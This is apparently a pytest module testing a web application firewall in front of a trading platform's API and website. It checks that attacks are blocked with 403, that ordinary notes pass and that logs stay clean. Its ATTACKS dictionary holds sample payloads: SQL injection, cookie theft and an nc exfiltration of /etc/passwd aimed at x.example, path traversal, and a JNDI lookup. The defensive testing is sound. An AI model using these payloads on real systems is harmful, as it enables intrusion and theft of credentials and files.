"""AT-09: the web application firewall in front of the website and the API.

The edge proxy runs with the configuration and the rules it has on the server. Behind it is a
program that says yes to everything, so an answer other than 200 is the firewall's.
"""

from __future__ import annotations

import json
import re
import secrets
import threading
from collections.abc import Iterator
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from typing import Any

import httpx
import pytest
from aadhi_contracts import operations

pytestmark = [
    pytest.mark.req("V3-05.02"), pytest.mark.at("AT-09"), pytest.mark.scenario("AT-09.15"),
]  # fmt: skip

ATTACKS = {
    "SQL": "1' OR '1'='1' UNION SELECT password_hash FROM users-- -",
    "script": "<script>document.location='//x.example/?c='+document.cookie</script>",
    "command": "; cat /etc/passwd | nc x.example 4444",
    "file": "../../../../etc/passwd",
    "Java": "${jndi:ldap://x.example/a}",
}
# What people write in notes, names and reasons, with words and signs that attacks use too.
ORDINARY = [
    "Bought on the breakout, sold half at 5% & moved the stop to cost.",
    "Don't chase: price > 2,450 and RSI < 30 -> wait for the next day's open.",
    "Select the top 5 from the Nifty 50 where the drawdown is lowest; update weekly.",
    "Exit or hold? 1 = exit, 2 = hold (my own rule, it's from 2019).",
    "Union Bank & HDFC Bank: drop the first, insert the second into the basket.",
    "Order by value; if qty=10 or qty=20 then use a limit order -- see the note.",
    "शेयर बाज़ार में धैर्य रखें। लाभ की कोई गारंटी नहीं है।",
    "Profit/loss: ₹1,234.50 (net), charges = ₹20 + GST @ 18%",
    "https://www.nseindia.com/get-quotes/equity?symbol=RELIANCE&series=EQ",
    "if close > sma(close, 20) and volume > 1.5 * sma(volume, 20):\n    buy(percent=10)\nelse:\n    exit()",
]


class _Yes(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def _answer(self) -> None:
        self.server.seen.append(self.path)  # type: ignore[attr-defined]
        self.rfile.read(int(self.headers.get("Content-Length") or 0))
        self.send_response(200)
        self.send_header("Content-Length", "0")
        self.end_headers()

    do_GET = do_POST = do_PUT = do_PATCH = do_DELETE = _answer

    def log_message(self, *args: object) -> None:
        pass


@pytest.fixture(scope="module")
def guarded(edge: Any, tmp_path_factory: pytest.TempPathFactory) -> Iterator[Any]:
    if edge is None:
        pytest.skip("the edge proxy is not installed")
    server = ThreadingHTTPServer(("127.0.0.1", 0), _Yes)
    server.seen = []  # type: ignore[attr-defined]
    threading.Thread(target=server.serve_forever, daemon=True).start()
    here = f"127.0.0.1:{server.server_address[1]}"
    names = {operation.owner for operation in operations.OPERATIONS} | {"web"}
    with edge(tmp_path_factory.mktemp("edge"), dict.fromkeys(names, here)) as running:
        yield running, server.seen  # type: ignore[attr-defined]
    server.shutdown()


@pytest.fixture
def client() -> Iterator[httpx.Client]:
    with httpx.Client(timeout=20) as opened:
        yield opened


def addresses(edge: Any) -> list[str]:
    """The API's own address, and the website's, which passes the browser's calls on."""
    return [f"http://127.0.0.1:{edge.api}", f"http://127.0.0.1:{edge.web}/api"]


async def test_nothing_the_platform_is_used_with_is_refused(
    platform: Any, guarded: Any, client: httpx.Client
) -> None:
    from .._platform import Workspace

    edge, _ = guarded
    before: list[Any] = []
    platform.record = before  # signing up and signing in, which come before the rest
    workspace = await Workspace.create(platform)
    await workspace.exercise()
    sent = [one for one in [*before, *workspace.sent] if not one.operation.internal]
    names = {one.operation.operation_id for one in sent}
    assert {"signIn", "verifyMfa", "submitOrder", "createImport", "createStrategyVersion"} <= names
    refused = {}
    for one in sent:
        if one.operation.phase != "beta":
            continue
        for address in addresses(edge):
            answer = client.request(
                one.operation.method, address + one.path, params=one.params, json=one.json,
                data=one.data, files={"file": ("tradebook.csv", one.file)} if one.file else None,
                headers={**workspace.manager.headers, **(one.headers or {})},
            )  # fmt: skip
            if answer.status_code != 200:
                refused[one.operation.operation_id] = (answer.status_code, one.path, one.json)
    assert not refused


def test_ordinary_sentences_and_any_password_pass(guarded: Any, client: httpx.Client) -> None:
    edge, _ = guarded
    refused = []
    for address in addresses(edge):
        for text in ORDINARY:
            body = {"name": text, "description": text, "spec": {"notes": [{"text": text}]}}
            if client.post(f"{address}/v1/strategies", json=body).status_code != 200:
                refused.append(text)
    for address in (f"http://127.0.0.1:{edge.api}/v1/auth", f"http://127.0.0.1:{edge.web}/session"):
        for text in ATTACKS.values():
            body = {"email": "a@example.com", "password": text}
            if client.post(f"{address}/sign-in", json=body).status_code != 200:
                refused.append(text)
    assert not refused


@pytest.mark.parametrize("kind", ATTACKS)
def test_an_attack_is_refused_and_not_written_down(
    guarded: Any, client: httpx.Client, kind: str
) -> None:
    edge, seen = guarded
    mark = secrets.token_hex(8)  # finds this request again in the log
    attack = ATTACKS[kind] + " " + mark
    before = len(seen)
    for address in addresses(edge):
        for answer in (
            client.get(f"{address}/v1/markets/instruments", params={"query": attack}),
            client.post(f"{address}/v1/strategies", json={"kind": attack}),
            client.post(f"{address}/v1/strategies", json={"spec": {"steps": [{"code": attack}]}}),
        ):
            assert answer.status_code == 403, answer.request.url
            assert answer.headers["content-type"].startswith("application/problem+json")
            assert answer.json()["code"] == "FORBIDDEN" and mark not in answer.text
    assert len(seen) == before, "a service saw an attack"
    firewall = [
        entry
        for line in edge.log.read_text().splitlines()
        if (entry := json.loads(line)).get("logger") == "http.handlers.waf" and "uri" in entry
    ]
    assert {entry["rule_id"] for entry in firewall[-6:]} <= {*range(1000920, 1000945), 949110}
    assert not any(mark in json.dumps(entry) for entry in firewall)


@pytest.mark.parametrize("kind", ["script", "file", "Java"])
def test_in_a_text_people_write_other_attacks_are_still_refused(
    guarded: Any, client: httpx.Client, kind: str
) -> None:
    edge, _ = guarded
    for address in addresses(edge):
        answer = client.post(f"{address}/v1/strategies", json={"description": ATTACKS[kind]})
        assert answer.status_code == 403


def test_a_body_that_is_not_what_it_says_is_refused(guarded: Any, client: httpx.Client) -> None:
    edge, seen = guarded
    before = len(seen)
    for address in addresses(edge):
        for body in (b'{"name": ', b'{"a":' * 200 + b"1" + b"}" * 200):
            answer = client.post(
                f"{address}/v1/strategies", content=body,
                headers={"Content-Type": "application/json"},
            )  # fmt: skip
            assert answer.status_code == 400 and answer.json()["code"] == "VALIDATION_FAILED"
    assert len(seen) == before
    assert not re.search(r"Coraza: ", edge.log.read_text()), "a rule logs what it matched"
